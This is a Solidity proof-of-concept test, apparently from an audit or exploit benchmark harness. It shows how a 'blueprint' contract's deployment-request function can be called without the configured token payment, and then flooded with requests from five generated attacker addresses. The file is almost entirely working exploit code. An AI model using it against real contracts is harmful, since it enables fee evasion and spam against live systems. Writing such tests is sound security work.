// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_298_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupPayment();
        _demonstrateFreeDeployment();
        _flood(5);
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _demonstrateFreeDeployment() private {
        uint256 beforeCount = blueprint.totalDeploymentRequest();
        bytes32 pid = keccak256("free-deployment-request");
        bytes memory data = abi.encodeWithSignature(
            "createProjectIDAndDeploymentRequest(bytes32,string,string)",
            pid, "x", "x"
        );
        bool ok = _bypass("freeDeploymentRequest", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertGt(blueprint.totalDeploymentRequest(), beforeCount, "no deployment request created");
    }

    function _flood(uint256 n) private {
        for (uint256 i = 0; i < n; i++) {
            uint256 pk = 0x1000 + i;
            address a = vm.addr(pk);
            _attacker(a);
            bytes32 pid = keccak256(abi.encodePacked("flood", i, a));
            vm.prank(a);
            blueprint.createProjectIDAndDeploymentRequest(pid, "x", "x");
        }
    }
}
